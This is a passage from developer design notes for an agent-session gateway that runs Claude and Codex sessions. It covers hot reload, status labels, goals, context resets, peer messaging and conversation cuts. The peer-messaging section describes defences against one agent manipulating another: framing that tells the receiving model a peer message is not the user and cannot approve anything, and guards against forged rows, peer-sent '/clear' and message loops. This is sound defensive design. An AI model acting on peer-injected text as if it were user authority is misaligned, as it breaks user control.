  a message queued behind it is answered, and on completion the CLI emits `task_notification` and
  **starts a new turn by itself**. Without an id it backgrounds every foreground task (the composer's
  "send now" sends first, then backgrounds, so the message is waiting at the boundary it creates).
- **Codex has no per-item background.** `turn/steer` is accepted mid-command but reaches the model
  only when the command ends; `turn/interrupt` kills the turn. `item/commandExecution/outputDelta`
  is what feeds codex's tail. `unified_exec` is stable and on by default in 0.158.0, and the running
  command is listed by the experimental `thread/backgroundTerminals/list` with a `processId`, so
  `thread/backgroundTerminals/terminate` could stop one command without the turn (not wired yet).
- **The action is gated by `EngineCapabilities.backgroundTasks`** (claude only) and offered on a
  running top-level Bash/Task/Agent row; a subagent's own Bash is not a foreground task of ours.

## Hot reload (`--hot-reload`)

Dev only, and only from a checkout. It re-evaluates every module under `packages/` in place and
hands the live runners to the new code, so an engine child process, its subagents and its shell
grandchildren survive an edit. `docs/DEVELOPMENT.md` has the shape; these are the ways to get the
carry wrong.

- **A carried runner brings its conversation.** `releaseSession` returns `conversation` in the
  `CarriedSession` and `adoptSession` primes `records.conversationOf` before the runner writes;
  without it the runner's first runtime write names no conversation and is refused. A cut still in
  flight when the old generation closes is left as its intent for the next generation's
  `cuts.recover` (§ Conversation cut).

- **`parking.close()` does not make a manager inert, and `#closed` was never meant to.** The guard
  covers the four write-throughs and the `session_closed` discard, not `#track`: a deferred
  `execution_dispatched` reaching a closed manager still arms a watchdog, and when it fires,
  `submitResult -> ensureLive -> #rebuild` builds a second runner for that id through the registry
  and factory of a generation that is over. That is why `watch()` retains its unsubscribe in
  `#watches`, and why `release()` exists.
- **Carry with `releaseSession`/`adoptSession`, never with `evict`/`register`.**
  `registry.register(runner)` re-attaches everything `onRegister` wires and nothing `createRunner`
  wires: `parking.remember` and `parking.watch` live outside that hook. A
  session registered the bare way stops being written through (no record on a rename or a
  `conversation_reset`) and a client `close` never discards its record, so it comes back dormant on
  the next start. It tests green because the pre-reload record is still on disk;
  `hot-reload-seam.test.ts` pins it by counting notifications and deletions across two servers.
- **Adopt before `listen()`, not after.** Between the port opening and the adoption, an attach for a
  carried id reads its dormant record and resumes a second engine child on the same transcript.
  Hiding the record for the duration only masks it, not from `hydrate`, `delete`, or a `DELETE`
  route; registering first removes the window, and `listInfo`'s registry filter then hides the
  record for free. The corollary is the failure path: a `listen()` that throws has already attached
  the new generation's watchers, so `startInstance` releases every carried session before it closes
  the half-built server. Release first, or `registry.closeAll()` kills the children the whole
  feature exists to keep.
- **Flush the old manager before `close()`, and let it close before the new one adopts.** `touch()`
  is fire-and-forget by design (the PATCH route has nobody to report to) and the queued write
  re-checks `#closed`, so a snapshot forced at the seam without `flush()` is silently skipped. Two
  managers in one process also share the file store's `${path}.${pid}.tmp`, so their writes to one
  id must never overlap: the sequence is the whole protection.
- **A closed generation never finishes a cut.** The reload does not wait for lifecycle locks, so a
  cut can still be awaiting a record write, the factory or the successor's startup when its
  generation closes. After every such await it re-checks: a `prepared` intent whose runner was
  carried away rolls back, a runner built after the close is disposed of unstarted, and settling
  writes run only while the intent is still committed. The next generation's recovery then owns
  the intent; a carried successor is resumed, never started twice (`cut-recovery.test.ts`).
- **A provider session is never carried; a reload is a restart for it.** Its executors close over
  the generation's `BridgeHub`, so a carried one fails every later bridged call with `no_client`
  while a client is attached, not merely the call in flight, and the manager's execution bookkeeping
  cannot be rebuilt from the runner. It goes through `snapshot()` and `persistLive` like any
  restart, which is why `--hot-reload` forces `persistLive: true` and interrupts a turn in flight
  before the write. `reloadPlan` keys that on the presence of `snapshot`, never on the engine name:
  "can this session persist itself" is the actual question.
- **`parking.adopt` registers first, watches from `lastSeq`, and touches once.** `#rememberDormant`
  has an ownership guard, so a `touch()` for a runner the new registry does not hold yet writes
  nothing. Watching from 0 instead of `lastSeq` queues one dormant re-save per historical
  `status_changed`, which on a long session is hundreds of file writes per reload.
- **A carried session runs the code it was born with.** Keeping the child alive means keeping the
  `SessionRunner`/`CodexRunner` object, the old generation's `packages/core`. An engine or protocol
  edit reaches new sessions only; do not debug "my change had no effect" on a carried one.
- **`RunnerCore` is a protected member of `EngineRunner`, so it never crosses the swap.** A carried
  runner keeps the `EngineRunner` and `RunnerCore` of the generation that built it; the new
  generation reaches it only through the `Runner` interface. Keep it that way: server code that reached for a runner's internals (or a
  `RunnerCore` export) would read the old generation's class against the new one's expectations.
  New adapter hooks (`sessionEnv`, `capabilities.forkSession`) are read off the new generation's
  adapters at create time and never touch a carried runner.
- **`registry.evict()` detaches as well as forgets**, and `onRegister`/`observe` may hand back a
  cleanup to make that possible. The hook is typed `unknown` rather than `void | (() => void)`
  because TypeScript forgives a stray return only against a bare `void`, and the narrower union
  would break every embedder whose hook is a one-expression arrow. Safe for `#park`, which clears
  the runner's subscribers first, so the cleanups are no-ops there.

## Session self-report (`session_info`)

- **The `workerdeck` tool carrier is now always on.** Before `session_info`, a claude session with
  peers and shells both off declared no `workerdeck` MCP server and a codex thread no
  `dynamicTools`; now both always carry at least `session_info`. A test asserting "no server" or
  "no dynamic tools" is asserting the old rule.
- **Claude reads context live, mid-tool-call.** The handler calls `getContextUsage()` (a CLI control
  request) while the CLI is waiting on the tool's own answer, and refreshes the rate-limit poll
  through `refreshUsage` (60s floor). Each probe races a 5s deadline and falls back to the log's
  last reading (`measured: 'last_turn'`), so a CLI that cannot answer mid-call costs five seconds,
  never the tool. The live read also emits `context_usage`, so asking moves every client's meter.
  Confirmed by hand on a real claude session (2026-10-06); no smoke asserts the live reading.
- **Claude's meter moves mid-turn on an estimate, not a reading.** `getContextUsage()` runs only at
  turn start, turn end, a compaction and a reset, so a long turn used to show its opening number
  throughout. Every top-level assistant message now emits a `context_usage` estimate (input +
  cache read + cache creation + output from its `usage`, `categories: []`, window and model from
  the last exact reading; none before the first). Subagent messages are skipped: their context is
  not the session's. The turn-end exact read replaces the estimate, and an exact read that an
  estimate overtook while in flight is not emitted, so a stale reading never overwrites a newer estimate.
- **Codex reads the active turn** (`contextTokens`/`contextWindow` from the latest
  `thread/tokenUsage/updated`) before falling back to the log. Rate limits on both engines come from
  the session's own `rate_limit` events, latest per window; `logCoalesceKey` already keeps only
  that one, and a window whose `resetsAt` has passed reports `usedPercent: 0`.
- **The provider engine measures context per step, not per turn.** `totalUsage` sums every step of
  a turn, which is not a context size; the runner keeps the last `finish-step`'s
  `inputTokens + outputTokens` (`stepContextTokens`), persists it in the parked snapshot, and
  clears it on `/clear`. The window comes only from `ProviderConfig.contextWindow` (a number, or a
  map keyed by model id, then alias); unset, the report keeps the used tokens, nulls the rest and
  says so in `context.note`. No model table is shipped on purpose: it would go stale silently.
  Provider rate limits are `null`: they exist only as vendor-specific response headers.

## Status label (`set_status`, `SessionInfo.statusLabel`)

A short status a session shows beside its name (`StatusLabel`: text up to 80, `setAt`; the wire keeps an optional
emoji that no client draws any more).

- **An agent's own status is Verb Noun: at most three words, no emoji** (Tobias, 2026-11-24; "Running Tests",
  "Needs Relay Key"). `agentStatusRefusal` (protocol) is the rule, and `set_status` refuses anything else with an
  error that teaches the format, so the agent retries; the tool takes no `emoji`. An operator's `PATCH` is not held
  to it.

- **The event log holds it, the runner config seeds it.** `status_label` events fold into
  `EventLog.statusLabel` (`undefined` = no set or reset seen yet, `null` = cleared), and
  `conversation_reset` folds it to `null`. `baseInfo` reads the log, falling back to
  `config.statusLabel` only while the log has said nothing: that is how a dormant wake (fresh log,
  config from the record) keeps it. `statusLabel` is a durable host-only config key.
- **Persisted by the dormant record, re-saved on every change.** `idleRecordBase` copies
  `info.statusLabel` into the record's config, and parking re-remembers on `status_label`. A
  label PATCHed onto a stored session is applied to **dormant** records only (`parking.relabel`); a
  parked one answers 409, because its snapshot log replays on wake and its last `status_label`
  would win over the record.
- **No expiry and no auto-clear on turns** (Tobias, 2026-10-06): the agent owns it through the tool;
  only a reset or an explicit clear removes it (a person's message drops only `waitingOn`, below). `set_status` is offered on every engine, like
  `session_info`, and goes through the normal permission path. `Runner.setStatusLabel` is optional
  so test fakes need not grow it; the route answers 501 without it.
- **Agents are told to use it.** The tool description alone left it mostly unused, so the session
  factory prepends `SET_STATUS_GUIDANCE` (core) to every **agent's** instructions, before its brief:
  never for a plain session, an engine without `systemInstructions`, or a host that passes its own
  `extraOptions.systemPrompt` (the Claude runner refuses both at once).
- **Agents are told their name.** Under the same conditions `agentIdentity(name)` goes first, before the guidance
  (`BuildOptions.name` on a create, `agentName` from the agent store on a wake). Instructions are fixed per engine
  start, so a rename reaches the agent on its next start or new conversation.
- **`waitingOn: 'human'` rides on the label.** The only accepted value (`'lead'` waits for lead triage);
  anything else is refused by `readStatusLabelInput` and the tool schema. A label replaces the whole label, so a new
  status without the flag clears it; reset, cut (`requestedConfig` strips the label) and an empty text clear it; park and
  wake keep it; the session going `running` does not. `attentionOf` reads it as `blocked`.
- **A person's message or card answer drops the flag** (Tobias, 2026-11-09; cards 2026-11-20): the gateway's WS
  `user_message` path (the only human send) and every resolved `permission_decision` (WS and REST) re-set the label
  with its text and emoji but no `waitingOn` (`services/answer-waiting.ts`), so an answered agent stops reading as
  blocked before it calls `set_status` again. Peer, lead, reset and cut prompts never clear it.

## Session failure (`SessionInfo.failure`, `attentionOf`)

`attentionOf(info)` (protocol, ported to Rust with goldens) names what a person must act on, **at most one reason**
in precedence order: `approval`, then `failed` (`info.failure` set), then `blocked` (`statusLabel.waitingOn ===
'human'`). An agent asking on a card usually also set the flag, and two chips for one question read as two tasks
(Tobias, 2026-11-20). `reasons` stays an array for the wire shape. Unread is never attention.

- **Lists read it through `listState`, never `sessionState`.** The state filter, the state sort, `teamState`, team
  Auto and the summaries switch to attention; `sessionState` stays activity only, because the gateway's shutdown drain
  sorts live sessions by it (a blocked but running agent must still count as `working` there).

- **Set**: `RunnerCore.fail()` keeps `{ message, at }` and `baseInfo` shows it, so a live failed runner carries it. Only
  Claude (engine death, `requireApiKey`) calls `fail()`; codex respawns and provider fails per turn. Parking's
  `session_closed` arm with `'error'` passes it (stamped with the conversation) to `store.delete(..., failure)`, which
  writes `SessionRecord.failure` instead of dropping the record: a failed first conversation is no longer
  `disposable()`. `#failStart` writes it beside `startFailed`, with `start: true`: the only failure Retry start
  (`POST /sessions/:id/conversations/retry`, expectedGeneration = `failure.conversation`) can answer. The fleet strip
  offers Retry only on those, and sends `failureAt` = the `failure.at` it shows: the gateway refuses (409) once a
  later attempt replaced that failure, so a stale strip never starts a third attempt. An engine death has no retry
  route: a woken session's death keeps its dormant runtime beside the failure, so the next message or open wakes it; a
  fresh session's death before any turn has no runtime left, and only a new conversation runs it.
- **Not set**: a crash `#retireCrashed` keeps dormant (asleep, the next open resumes it), a clean `'server'` end, an
  interrupt or a park. `absentStatus`'s `failed` for a record without runtime is a status, not attention.
- **One home: the record.** Gateway-side failures (`#failStart`: a start that did not take, a conversation that could
  not be saved) live only on `record.failure`, written after `#failStart` awaits the parking drain; never copy it into
  `runtime.info`, or every clear site needs a second clear. The list and `GET /sessions/:id` merge it into a live or
  stored info that lacks it (`withStoredFailure`, via the unserialized `records.peek`), only for the same conversation;
  mutation lookups never add that read. Peers and `parking.listInfo` do not see it. The dormant
  projection (`idleRecordBase`) strips a runner's `failure`, so a crash `#retireCrashed` keeps is never attention.
- **Cleared**: any `saveRuntime` (a runner for the session runs again: wake, Retry start, new conversation), the
  start transaction in `#startCommitted`, `#confirm`, `closeLocked`. `recordInfo` never shows it on a closed record.
- **The card never shows an empty line.** Protocol's `cardStatus` falls back label, the checklist item
  in progress, the title, then a state word; the UI draws the fallbacks a shade dimmer.

## Session goals (`set_goal`, `goal_*` tools, `SessionInfo.goal`)

A goal is engine state (Claude `/goal`, codex thread goals) the runner normalizes; the gateway owns who may change it.

- **One change path.** REST, WS and the agent tools all go through `GoalService.change`: capability and input
  (`readGoalInput`), `refuseJobInput`, provenance, then the issue under the lifecycle lock (the caller's guard re-run:
  REST's generation header and scope recheck, the socket's bound runner and conversation, the tool's caller and
  target conversation; the cut gate; the registry still holding the same runner; the vet again on the live info).
  The engine's confirmation is awaited **outside** the lock: a Claude session mid-turn applies `/goal` only after the
  turn, and holding the lock that long would stall every cut and close. Past `goalConfirmWaitMs` (5 s) REST answers
  202 `pending` and the tool answers "requested"; a late refusal goes to `onDiagnostic` ('goal').
- **A tool call must never wait for its own turn.** An agent setting its own Claude goal is inside the very turn the
  `/goal` queues behind, so the bounded wait is what keeps that from deadlocking.
- **Provenance.** Humans stamp `setBy: human` and may change any goal. An agent's write stamps `{ kind: 'agent',
  sessionId, name }`. An unfinished human goal (any state but `met` or `failed`) answers an agent 403; once it is met or
  failed an agent may replace or clear it, and the result is stamped as the agent's.
- **Reach.** No `target` is the caller. A target is accepted only as a local member of the team the caller leads
  (`agents.members`, by id or name), and only where the peer rule lets the lead send to it (`scopeMatches` +
  `peerOps(...).send`). Anything else, a member aiming at its lead included, is refused with the same line. The check
  runs again inside the lock on the captured target id: a member that left the team, or whose scope or owner rule
  changed, during the wait is refused there.
- **Dormant sessions are woken** (`parking.ensureLive`, then the attach's `restored` wait), like a peer send: the change
  needs the engine. Two exceptions answer from the record: a clear with no goal is a no-op, a pause with none is 409.
- **The record keeps a tombstone.** Parking folds every `goal_changed` into its remembered config, so the dormant record
  writes the goal, or `null` once one was cleared (absent means never known), and a rebuild re-applies it after the host
  hook. Ticks that only move counters (codex usage) skip the write. `requestedConfig` drops `goal`: a cut starts n+1
  without one, and the log folds `conversation_reset` to `null`.
- **A cut pauses an active codex goal first.** After the intent is written and before the old runner closes,
  `ConversationCuts` calls `pauseGoal(true)` once, bounded by `CUT_GOAL_PAUSE_MS` (2 s), errors ignored: codex would
  otherwise keep n's goal active and continue it whenever that thread is resumed. A rolled-back cut leaves it paused.
- **Idle sleep keeps a codex goal running.** `EngineSleepTimers` refuses an idle sleep while a codex session's goal is
  active and re-arms on `goal_changed`, so pausing it lets the timer fire. Explicit sleep is the runner's to pause
  first. Claude never starts a goal turn by itself, so its goals do not hold sleep off.
- **A peer's `/goal` is text.** Peer sends go through `sendMessage` with an `origin` (the envelope), never through the
  goal path; `goals.test.ts` and `peer-relay.test.ts` pin it on the gateway and relay paths.
- **Clients draw a goal from `protocol`, never their own words.** `goalNoticeRow(notice, goal)` is the transcript
  row (an ordinary `notice` item, so the TS renderers need nothing new); `cardStatus` puts `goalCardText` between the
  status label and the checklist (a met goal leaves the card); `goalHoldsEngine` is the codex "keeps the engine awake"
  hint; `goalBudgetChange` turns a budget field into untouched (omitted), removed (`null`) or a number. The reducer
  holds `TranscriptState.goal`, seeded from `SessionInfo.goal` until an event names one, and `conversation_reset`
  sets it to `null`. The Rust core mirrors all of it (`vm/goal.rs`, `TranscriptState.goal` as `Option<Option<_>>` so
  a held `null` survives a seed, `CardStatusSource::Goal`) and the native apps read `SessionChrome.goal`/`goals`;
  parity is pinned by the `goals`/`goal-reset` corpus cases and the `goal.*` view-model goldens.
- **A human goal change names the conversation the person saw.** Web and VS Code pass `info.conversation` to
  `setGoal`/`clearGoal`/`pauseGoal`, which sends it as the generation header instead of the client's cached one: an
  editor left open across a cut is refused (stale generation) rather than setting the old task on n+1.
- **A resumed Claude transcript replays every `/goal`, host ones included, as a raw `<command-name>/goal` user row.**
  `claudeHistoryEvent` marks it synthetic (`isReplayedGoalCommand`): the row carries no outcome (the CLI may have
  refused it), so it is hidden rather than drawn as a success.

## Agent context reset (`context_reset`, `agentContextReset`)

- **Behind a gateway every reset is a cut, a named session's too.** The turn-end run is
  `ConversationCuts.clearOnIdle(runner, 'context_reset', prompt)`: conversation n+1 under the same
  id, the prompt its first message (`pendingPrompt`), the identity row untouched. It follows every
  cut rule (§ Conversation cut): it waits for an idle with no unanswered input and never discards.
  A refusal or a rollback before the commit leaves n as it was; a start that fails after the commit
  keeps n+1 with `startFailed` (§ Conversation cut). Either way the error goes to `onError`. The
  agent's reason shows as a notice opening the new conversation.
- **The tool schedules; the gateway runs it.** `context_reset` can only ever be called mid-turn, so
  the handler records `{ prompt, reason }` in `ContextResetService` and answers "scheduled, end your
  turn". It refuses up front, so the agent sees why: not granted, a job run, a reset already
  scheduled, the rate limits, or input the engine cannot confirm (`UNCONFIRMED_INPUT`). The run
  waits for the next `status_changed: idle`.
- **A turn that ends in an error cancels it.** A `turn_result` with `isError` between the request
  and the idle drops the pending reset, which covers an interrupt. The tool's answer already tells
  the agent so. A session that closes or leaves the registry drops it too.
- **Rate limits are in-memory, per gateway generation, keyed by the session id.** `minIntervalMs`
  (10 min) and `maxPerHour` (3) count completed resets only; the id is stable, so they hold across
  the cut, and a hot reload or restart forgets them. That is deliberate: the limits stop a confused
  loop, not a determined operator.
- **The grant is decided at build, like the shell tools.** `buildRunner` stamps
  `config.contextReset` (transient, never persisted) from request `agentContextReset` ??
  profile `defaults.agentContextReset` ?? the gateway `default`. The engines register tools once
  (claude MCP server at query start, codex `dynamicTools` at thread start), so there is no live
  toggle inside a running engine. But the factory re-applies the grant **every time it builds a
  runner** (create, cut, dormant wake, park restore), so a changed gateway or profile default
  reaches an existing session at its next build; only an explicit request field is durable.
- **Without a gateway cut, it is clear-then-prompt.** A standalone `ContextResetService` with no
  `cut` calls `clearContext({ agentReason })`, waits for the `conversation_reset` (60 s deadline),
  then `sendMessage(prompt)`; waiting for the event matters on claude, whose `clearContext` only
  queues `/clear`. Claude stamps the reason on the CLI's own reset (`#takeAgentReset`); a human
  `/clear` typed between the request and that event would carry the agent's reason.
- **Self, or a lead's own member.** `context_reset` resets only its caller. The one other door is
  `peers_reset` (§ Peer messaging): a lead resets one of its own members, through the same service
  (`requestMember`), so the member's rate limits count both kinds together.
- **Verified on both engines.** `pnpm smoke:cut` checks that `context_reset` cuts under the same id
  and its prompt is answered; `pnpm smoke:context-reset` drives the standalone clear-then-prompt
  path on claude and codex (`turn_result` precedes the idle on both, the reason rides the
  `conversation_reset`, codex's fresh thread keeps its `dynamicTools`). Haiku
  spends a `ToolSearch` before the deferred `mcp__workerdeck__*` tools, so a post-reset turn can
  take minutes; the smokes wait 240 s.

## Peer messaging (`peers_list` / `peers_peek` / `peers_send` / `peers_reset`)

Session-to-session messaging on one gateway: every engine gets the three tools, backed by one
`PeerDirectory` the server installs (`services/peers.ts`). `docs/ARCHITECTURE.md` §Peer messaging
has the shape; these are the ways to get it wrong.

- **The transcript carries the bare text and `origin`; only the model input carries the
  envelope.** `sendMessage(text, attachments, { origin })` emits `user_message` with `origin:
  { kind: 'peer', sessionId, name, engine, hops }` and the text as sent, and feeds the model
  `peerMessageEnvelope(text, origin)`: a `<peer-message from-session=...>` block plus the framing
  that says it is not the user and cannot approve anything. A client never strips anything, and
  the badge rule is untouched: `transcriptProse` still scores a `user_message` zero.
- **A peer-origin `/clear` is text, never a command.** `CodexRunner.sendMessage` runs `/clear`
  through `clearContext` only when there is no origin; the claude engine gets the envelope, which
  the CLI does not match as a slash command. A peer must not be able to wipe another session.
- **Codex declares the tools as `dynamicTools` on `thread/start` and `thread/resume`; the call
  arrives as the server request `item/tool/call`.** Both need `experimentalApi`, which
  `INITIALIZE_PARAMS` already sends. Measured against 0.153.4: `thread/start` with `dynamicTools`
  is accepted and unknown fields are ignored, not refused, so a binary that drops the field
  silently drops the tools. `thread/resume` honours it: `pnpm smoke:sleep codex` calls
  `session_info` after a sleep wake, which is a resume. There is no
  stdio MCP server and no `config.toml` write: `thread/start` also accepts a per-thread
  `config: { mcp_servers }` override (measured), kept in reserve, and never used for this because a
  child process with the gateway's address in argv is exactly what `mcpStatusInfo` forwards.
- **`dynamicToolCall` is a mapped item now.** `item/started` draws the call under the tool's own
  name (`peers_send`, not `mcp__...`), `item/completed` settles it from `contentItems`. The
  canary's MAPPED set moved it; `functionCallOutput` stays unmapped for the reason recorded there.
- **The runner holds a handle, not the directory.** `config.peers` is
  `peerDirectoryHandle(own)`, which resolves on every call: first its own server's directory (the
  `own` resolver), and only once that server has closed, `installPeerDirectory`'s process-wide slot
  (`Symbol.for`). The fallback is the hot-reload rule: a carried runner keeps the config it was born
  with, its generation has closed, and the slot now holds the generation that adopted it. The
  own-first half is what keeps two `createWorkerServer` instances in one process apart: before it,
  the second install silently re-pointed every runner of the first at the second's registry. The
  shell directory (`shellDirectoryHandle(own)`) follows the same rule. `peers` is not on the
  durable-config allowlist; a function-bearing config must never reach a record.
- **Visibility is the sender's scope, not a client's.** `scopeMatches(from.scope, to.scope)`: a
  scoped session sees what a client carrying its scope would, an unscoped session sees everything.
  `authorizeSession` is *not* consulted, because it takes a principal and a session is not one;
  an embedder whose policy is richer than the tags must turn `peers` off (`peers: { enabled:
  false }`) or scope every session. A miss is "no such session", never a different word.
- **`peek` never wakes and never drives.** It reads a live runner's log through
  `subscribe(..., 0, { truncateResults, imageRefs })` and detaches at once, and a dormant session
  answers `live: false` with its stored `info`. `send` is the only path through
  `parking.ensureLive`, and it goes through `Runner.sendMessage`, so every engine's mid-turn rule
  applies unchanged: claude buffers in `InputQueue`, codex `turn/steer`s, provider chains a turn.
- **A peer's name travels twice, and a transcript resolves it from either.** `peers_send` answers
  the model in prose, so the recipient's name only reaches a client inside
  `peerDeliveredPrefix(sessionId, name)`, read back by `peerDeliveredTo`. That receipt names the
  target; an arriving `user_message`'s `origin` names the sender. `peerNamesOf(items)` collects
  both, and `peerSendTarget(item, names)` prefers the receipt, then what the rest of the transcript
  knows, then the short id - so a send whose receipt predates the naming (or whose target had no
  title yet) draws as a name the moment that peer speaks. A name never comes from a live sessions
  list: the transcript has to read the same on replay as it did live.
- **`#Name` is a hint the gateway resolves, and only for a human.** The composer writes
  `peerMentionSlug(title, id)` after the `#`; `mentionsFor` folds it with `peerMentionKey`
  against the **composed** directory's `list(from)`, relay rows included (local rows first) - so
  scope, self-exclusion, ordering and the scoped-sender-stays-local rule are the *same* rules
  `peers_list` answers with, and the picker reads that same list over `GET /sessions/:id/peers`.
  Resolving against `PeerService.list` alone is how remote names once went unresolved - and `withPeerContext` appends
  `peerMentionsEnvelope` to the **model input only**. The transcript keeps the bare typed text,
  exactly as it does for `peerMessageEnvelope`. `routes/ws.ts`'s `user_message` is the only place
  `SendMessageOptions.mentions` is ever set, which makes the invariant structural: **`origin` and
  `mentions` are mutually exclusive - `origin` means a model wrote the text, `mentions` means a
  human did.** `peers.send` must never set it, or a model could write `#Astra` and have the
  gateway hand a third session an authoritative block about it. A slash command is skipped whole
  (`isSlashCommand`), since the CLI matches a command on the entire message and codex's `/clear`
  guard compares it exactly; resolution failures are swallowed, because a hint must never cost
  the message it was a hint about; and an empty scan returns before the directory is asked, so
  an ordinary message pays one regex pass. Unknown names, the sender's own name and out-of-scope
  peers all resolve to *nothing at all* - silence, the same posture `peers_send` takes. A shared
  title resolves to the most recently active and names the others in `also-matched`.
  `escapeAttr` is stricter than it was for exactly this: a title is model-authored, so control
  and format characters go, newlines collapse (a forged sibling row's only route), and the value
  clamps.
- **The client's `#` allowlist is a live list, and that is allowed here.** `scanPromptTokens`
  badges a `#Name` only against the sessions this client can currently name, so a mention drawn
  today draws plain once that peer is renamed. That does **not** break "a name never comes from a
  live sessions list": the rule binds *substitution* - `peerSendTarget` drawing a name where an id
  was - and here the characters on screen are `#Astra` either way. Never render a resolved title
  in place of a typed token.
- **`peers_reset` is the lead's, for its own members, within one owner.** `peerOps(...).reset` is
  true only when the target's `agent.lead` is the sender's agent id and both share an owner (the
  `ALL_OPS` branch); a cross-owner team, a teammate, a shared card and anything relayed get
  `false`, and `peer-relay.ts` refuses every `gateway:session` id outright. It needs no grant on the
  member (`agentContextReset` is the member's permission to reset *itself*), but it is gone when
  the gateway turns agent resets off (`agentContextReset: false`), since it runs on that service.
- **A reset never takes what the human is waiting on.** It is refused while the member has a
  pending approval, a `waitingOn: 'human'` status, or a running shell. The same check, plus "its
  lead still exists", is the `guard`: asked when the turn ends and again inside the cut's lifecycle
  lock (`clearOnIdle` carries it into `cut(id, request, guard)`), because a cut that waits on
  unanswered input can sit through a whole further turn. A refusal drops the reset (`onError`);
  the lead is not told. It waits for idle like every cut (reason `peer_reset`); the notice opening
  the new conversation names the lead and its session id.
- **The lead's prompt is a peer message, never the cut's first prompt.** A cut's `pendingPrompt`
  is sent as a plain `user_message`, which the member would read as its human. So the cut carries
  no prompt, and `done` hands the prompt over through `deliver` with the lead's `origin` once the
  cut ran, re-reading both sides (the cut built a new runner). The hop bound is checked when the
  reset is scheduled, and the hand-over skips the per-minute limit (the reset has its own), so it
  rarely refuses after the cut; when it does, or a crash falls between the commit and the
  hand-over, the prompt is lost to `diagnose('peer-reset')` and the member sits idle.
- **The loop guard is a hop chain reset by a human.** Each delivery carries `hops` (every session
  the exchange has passed through); the service remembers the last chain each session *received*
  and extends it when that session sends. A `user_message` with no `origin` clears it. Past
  `maxHops` (12) a send is refused with a reason that tells the model to ask its user. Beside it:
  `perMinute` (10) per sender-target pair, `maxMessageChars` (16k) with "write a file, send the
  path" as the refusal.

## Conversation cut (`ConversationCuts`, `POST /sessions/:id/conversations`)

A session id is stable for its whole life. A cut ends conversation n and starts n+1 under the same
id, for every session, named or not. Doors: `POST /sessions/:id/conversations` (and `/discard`),
a typed exact `/clear` and WS `clear_context` (both queued until idle),
and the agent's `context_reset`. The shape is in `docs/ARCHITECTURE.md` § Session lifecycle, the
code map in `docs/PACKAGES.md` server.

- **One record, one write.** Everything a cut changes lives in the session's one `SessionRecord`.
  The commit is a single `transactDurable`: history entry appended (with its frozen `auth`),
  `conversation` = n+1, `running` = the exact target, `runtime` = a dormant record with no engine
  id and the committed epoch, `pendingPrompt`, `cut.phase = 'committed'`. The identity index is read
  at validate time and never written by a cut. A field the cut needs kept in a second file, or
  written in a second step, leaves a dormant record that names n's engine conversation after a
  crash.
- **`generation` is `conversation`; `epoch` is not.** n counts conversations; epoch is the replay
  log's generation and also bumps on every dormant wake. A cut commits `epoch + 1` and the fresh
  start uses it as is, never `rebuildRunner`'s own increment.
- **Every mutation names its conversation, and is checked again under the lock.** Three rules,
  never defaulted:
  - ordinary session mutations (`/sessions/:id/*`, `DELETE /sessions/:id` included) carry the
    `x-workerdeck-generation` header (`GENERATION_HEADER`); missing or stale is 409;
  - the conversation POSTs (new, `/discard`, `/retry`, `/pending`) and `DELETE /agents/:id` take
    `expectedGeneration` in the body; missing is 400, stale is 409;
  - `DELETE /sessions/:id/conversations/:n` needs neither, since n is in the path.

  Every WS command except `shell_attach` / `shell_detach` carries `generation`. A route decides auth and the generation
  once before the lifecycle lock and again inside it (the guard closure in
  `routes/conversations.ts`, `expectedConversation` in `routes/sessions.ts`): a call queued behind
  a cut must never land on n+1. A socket is bound to the runner and the n it attached to; after
  the cut its commands are refused (`CONVERSATION_ENDED`). `packages/client` stamps the token a
  command was created with and never rewrites it on a resend; prompt acks key on `${id}:${n}`.
- **Runtime writes carry a write token.** Every parking save or clear names `info.conversation`;
  `SessionRecords` refuses a mismatch (`StaleConversationError`) and a write that names none
  (`MissingConversationError`), so a parking write queued behind a cut can neither bring n's runtime
  back over n+1 nor clear n+1's. `records.conversationOf` is a cache: a serialized `get` or
  transaction sets it from the record it read or wrote, while `list` and a hot-reload carry
  (`adoptSession` priming it) are unserialized and may only raise it, never lower it, so a read
  that started before a commit cannot undo it.
- **Lock order: lifecycle lock, then parking fence, then a short record transaction.** Never the
  reverse. A transaction's merge callback is synchronous: it never awaits parking, a runner or
  another queued op (the transaction itself awaits only the store's own read and write). `LifecycleLocks.run` is not reentrant: `cut`, `retryStart`
  and `settlePendingPrompt` take it themselves, so never call them while holding it; the mutating
  `/sessions/:id` routes hold it, which is why close is `closeLocked`. A multi-id run (retire with
  its members) sorts the ids and acquires them once.
- **Validate before destroying anything.** Inside the lock, in order: the caller's guard; closed or
  tombstoned (404); stale generation; a cut in flight; `startFailed` (retry it first); an
  `uncertain` prompt (409 `uncertain_prompt`); a job run; busy; unanswered input; parked mid-turn.
  Then the target is resolved from `requested` (or a REST `target`) and vetted like a create. A
  refusal leaves everything as it was. Only then the gate goes up (sends, wakes, peer deliveries and
  execution results answer `a new conversation is starting`) and the parking fence drains. A wake
  that registered a runner while the checks ran refuses the cut (`WOKE_DURING_CUT`): that runner
  was never vetted.
- **Unconfirmed input is never discarded on its own.** `Runner.pendingInput()` counts input the
  engine took and has not consumed: claude stamps each send with a uuid and only a frame naming it
  clears it; nothing is inferred from timing, and an interrupt is never consumption. A typed turn
  stamps its first assistant and stream frame only, so a send folded in mid-turn is named on the
  **result's `user_message_uuids`** and nowhere else; a result's lone `user_message_uuid` is not
  evidence (it may name a failed delivery), and neither are `queued_turn_count` or a
  `queued_command` attachment (one is written for a fold an interrupt cancelled). While
  it is non-zero a cut is 409; when the engine cannot confirm consumption the body has code
  `unconfirmed_input`, `conversation`, `inputRevision`, `pendingInput` and `mayIncludePeer`
  (`Runner.inputSnapshot`). Only a person's `POST .../conversations/discard { expectedGeneration,
  inputRevision }` cuts past it: the revision is compared synchronously right before the gate, with
  no await between, so any input since answers `input_changed` with the new set to confirm. The
  revision is a per-runner nonce plus the input count, so no sleep, wake or rebuild matches an old
  one. There is no force flag. `context_reset`, typed `/clear` and `clear_context` never discard: a
  queued one meeting unconfirmed input is dropped with its reason, and `context_reset` refuses up
  front.
- **A queued cut is level-triggered and bounded.** `#queueOnIdle` re-reads the state on every runner
  event and never waits for one transition: an idle that already happened emits nothing more, and a
  late receipt can clear pending input while the status stays idle. Idle with nothing pending cuts;
  idle with pending input waits `stallMs` (10 s) for the turn it should start, then drops with
  `UNANSWERED_STALLED`; a non-idle status disarms the bound; a gateway close drains every queued cut
  with `QUEUED_CUT_RELOADED`. Every drop reaches its caller (`CutOutcome` carries the reason): a typed
  `/clear` gets a `protocol_error` plus a `notDelivered` ack, never silence, and the `context_reset`
  adapter rejects, so a reset that never ran is never counted against the rate limit. Any new
